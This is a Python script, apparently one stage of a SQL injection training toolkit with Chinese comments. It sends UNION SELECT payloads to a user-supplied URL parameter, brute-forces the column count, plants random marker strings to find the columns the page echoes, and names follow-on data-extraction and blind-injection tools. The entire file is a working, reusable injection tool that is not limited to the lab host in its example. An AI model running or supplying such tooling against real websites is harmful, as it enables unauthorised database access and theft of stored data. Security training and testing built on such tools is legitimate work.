#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import os, sys
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from sqli_common import *
"""
UNION 回显探测 —— 找出哪几列会显示在页面上
------------------------------------------------------------------
UNION SELECT 要求前后列数一致，多一列少一列都报错，这就顺便验了列数。
把每列塞一个独特标记（M1 M2 M3），响应里出现哪个标记，哪列就是"看得见"的。
看得见的列，就是后面所有取数据的出口。
"""
import argparse, urllib.parse

def build(url, key, orig, payload, comment, quote, empty_left=False):
    return build_inject_url(url, key, orig, payload, comment, quote, empty_left=empty_left)

def main():
    ap = argparse.ArgumentParser(
        description="UNION 回显探测：给定列数，把每列换成独特标记，看哪几列会回显到页面。",
        epilog="例：python 02_union/union_probe.py --url \"http://lab/vuln/get?id=1\" --param id --cols 3 --quote \"\"")
    ap.add_argument("--url", required=True, help="目标 URL（带参数）")
    ap.add_argument("--param", help="注入参数名，默认第一个参数")
    ap.add_argument("--cols", type=int, help="列数（用 orderby_probe.py 先探出来）。不写就自动扫")
    ap.add_argument("--union-scan", action="store_true", help="自动从 1 列试到 --max，找不报错的列数")
    ap.add_argument("--max", type=int, default=20, help="自动扫时的列数上限，默认 20")
    ap.add_argument("--quote", default="'", help="闭合引号，数字型传空字符串")
    ap.add_argument("--comment", default="-- -", help="注释符，默认 -- -")
    ap.add_argument("--base", help="参数原始值，默认取 URL 里的")
    ap.add_argument("--header", action="append", help="附加请求头")
    ap.add_argument("--cookie", help="Cookie")
    ap.add_argument("--timeout", type=float, default=10, help="超时秒数")
    ap.add_argument("--json", action="store_true", help="输出 JSON")
    a = ap.parse_args()

    hd = parse_cli_headers(a.header, a.cookie)

    u = urllib.parse.urlparse(a.url)
    qs = urllib.parse.parse_qs(u.query, keep_blank_values=True)
    key = a.param or (list(qs)[0] if qs else None)
    if not key:
        die("URL 没有参数，用 --param 指定")
    orig = a.base or (qs.get(key, ["1"])[0] if qs.get(key) else "1")

    base = http(a.url, headers=hd, timeout=a.timeout, retries=1)
    if base.status == 0:
        die("连不上服务器，先确认服务在跑")
    ok("基线 %d / %dB" % (base.status, base.length))

    # 每轮用随机盐，避免标记和原页面文字撞车；标记用字符串字面量，SQLite/MySQL/PG 都认
    salt = rand_tag(4)
    def tags(n):
        return ["M%s_%d" % (salt, i + 1) for i in range(n)]

    def fire(n, marks=True, empty_left=True):
        cols = ["'%s'" % t for t in tags(n)] if marks else ["NULL"] * n
        pl = " UNION SELECT " + ",".join(cols)
        r = http(build(a.url, key, orig, pl, a.comment, a.quote, empty_left=empty_left),
                 headers=hd, timeout=a.timeout, retries=1)
        if r.status == 0:
            r = http(build(a.url, key, orig, pl, a.comment, a.quote, empty_left=empty_left),
                     headers=hd, timeout=a.timeout, retries=2)
        return r

    def bad_resp(r):
        return r.status == 0 or r.status >= 500 or is_db_error(r.text)

    # ---- 自动扫列数 ----
    if not a.cols:
        if not a.union_scan:
            info("没给 --cols，自动从 1 列试到 %d 列（也可以直接 --cols N 跳过）" % a.max)
            a.union_scan = True
        info("自动扫描列数：从 1 试到 %d" % a.max)
        found = None
        for n in range(1, a.max + 1):
            r = fire(n, marks=False, empty_left=True)
            if r.status == 0:
                die("扫描列数时请求超时（网络失败，不代表列数不对）。重试或加大 --timeout")
            if not bad_resp(r):
                found = n
                ok("列数 = %d（UNION SELECT %d 个 NULL 并进去了）" % (n, n))
                break
        if not found:
            die("1~%d 列全失败。可能不是 UNION 型，或者该换注释符/引号" % a.max)
        a.cols = found

    # ---- 打标记找回显列：先让左边原查询空掉（AND 1=2），不行再退回原写法 ----
    r, used_empty_left = None, True
    for empty_left in (True, False):
        r = fire(a.cols, marks=True, empty_left=empty_left)
        if not bad_resp(r) and any(t in (r.text or "") for t in tags(a.cols)):
            used_empty_left = empty_left
            break
    if bad_resp(r):
        bad("刚才那次 UNION 报错了：")
        for line in (r.text or "").split("\n")[:4]:
            if line.strip():
                print("    " + line.strip()[:160])
        warn("常见原因：①列数不对 ②前面的列不是 NULL 也能塞字符串 ③注释符没吃掉后半句")
        sys.exit(1)

    visible, invisible = [], []
    for i in range(a.cols):
        (visible if tags(a.cols)[i] in (r.text or "") else invisible).append(i + 1)
    if not visible and used_empty_left:
        warn("让原查询为空（AND 1=2）后仍无回显：可能页面不直接回显标记，或这是盲注")

    if a.json:
        json_out({"url": a.url, "param": key, "columns": a.cols,
                  "visible": visible, "invisible": invisible,
                  "empty_left": used_empty_left, "response_len": r.length})
        return

    print()
    if visible:
        ok("回显列：%s" % ", ".join("第%d列" % i for i in visible))
        if invisible:
            info("不回显：%s（数字型列或没被模板输出）" % ", ".join("第%d列" % i for i in invisible))
        print()
        info("下一步抽数据：python 02_union/union_extract.py --url \"%s\" --param %s --cols %d --pos %d --what version"
             % (a.url, key, a.cols, visible[0]))
    else:
        bad("一个标记都没回显 —— 数据可能进了页面但被 HTML 转义/过滤，或者这是盲注")
        info("盲注别绕路：直接用 04_bool/bool_compare.py 或 05_time/time_engine.py")

if __name__ == "__main__":
    main()
